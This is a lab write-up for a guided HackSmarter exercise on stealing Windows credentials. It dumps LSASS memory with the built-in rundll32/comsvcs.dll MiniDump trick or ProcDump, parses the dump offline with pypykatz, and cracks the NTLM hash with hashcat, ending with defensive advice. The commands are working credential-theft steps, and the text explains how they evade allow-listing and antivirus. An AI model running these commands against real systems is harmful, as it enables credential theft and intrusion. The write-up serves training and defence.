# Attacking LSASS (Easy, Guided) - Windows

**HackSmarter lab:** https://www.hacksmarter.org/courses/4261d023-900a-443b-8d10-cdc2ee2dddb5/take

> **Chain:** with Administrator RDP access to a standalone Windows host, dump the `lsass.exe` process memory using a living-off-the-land binary (no third-party tool uploaded), pull the dump offline, and parse it to recover a user's NTLM hash - then crack the hash to its plaintext password.
> Per-deployment hashes/passwords rotate; shown here only as format examples.

## Target

A single Windows host exposing only RDP (3389). Given credentials: local `Administrator`. The lab teaches three ways to dump LSASS (Task Manager, ProcDump, and a native-binary LOLBIN) and then offline parsing with Pypykatz.

## Why LSASS is the target

`LSASS` (Local Security Authority Subsystem Service) enforces security policy and, because it handles logons, holds credential material in process memory: NTLM hashes, Kerberos tickets, and - on older/misconfigured systems - cleartext. Dumping its memory and parsing it offline recovers those secrets. Dumping LSASS needs **administrative privileges** (specifically `SeDebugPrivilege`, which the built-in Administrator holds by default).

## Dump LSASS with a native binary (LOLBIN) - no tool upload

`rundll32.exe` can call `MiniDump` inside the built-in `comsvcs.dll` to snapshot a process by PID. Because it is a signed Microsoft binary already on disk, nothing is uploaded:

```powershell
# find the PID, then dump (run elevated / as the built-in Administrator)
$p = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p C:\Windows\Temp\lsass.dmp full
```

(The lab also demonstrates the GUI route - Task Manager > **Details** tab > right-click `lsass.exe` > *Create memory dump file* (a `.DMP`) - and **ProcDump** from Sysinternals: `procdump.exe -accepteula -ma lsass.exe out.dmp`. All three produce the same full memory dump.)

## Parse offline with Pypykatz

Transfer the `.dmp` to a Linux attacker box and parse it (a pure-Python Mimikatz; running Mimikatz on the target itself is noisy and AV-flagged):

```
$ pypykatz lsa minidump lsass.dmp
...
username  tyler
NT        <32-hex NTLM hash>
password  None          # modern Windows: no cleartext stored
```

Modern Windows (8.1 / Server 2012 R2+) stops cleartext credential storage by default, so `password` is `None` - but the NTLM hash is enough to crack or to pass-the-hash.

## Crack the NT hash

```
$ hashcat -m 1000 hash.txt rockyou.txt
<nt-hash>:<recovered-password>     # the lab user's password was a trivial rockyou entry
```

## Why it works / root cause

- LSASS **must** hold credential material to service logons; any admin-level process can snapshot its memory.
- A **signed OS binary** (`comsvcs.dll` via `rundll32`) performs the dump, so simple allow-listing / "no unknown tool" controls do not stop it.
- **Offline parsing** moves the noisy step (Mimikatz) off the target, defeating on-host AV detection of the parser.
- A **weak account password** falls to a wordlist once its NT hash is recovered.

## Defence

- Enable **LSA Protection (RunAsPPL)** so only signed processes can read `lsass` memory, and **Credential Guard** (VBS-isolated secrets) - note Credential Guard does *not* stop you creating a dump file, it stops the dump from containing the protected secrets.
- Remove **WDigest / AutoLogon** (`DefaultPassword` in the Winlogon registry key caches a plaintext password) and set `LsaCfgFlags` to enable Credential Guard.
- Restrict local-admin/RDP, monitor for `comsvcs!MiniDump` and Task Manager dumps of `lsass`, and enforce strong, non-dictionary account passwords.
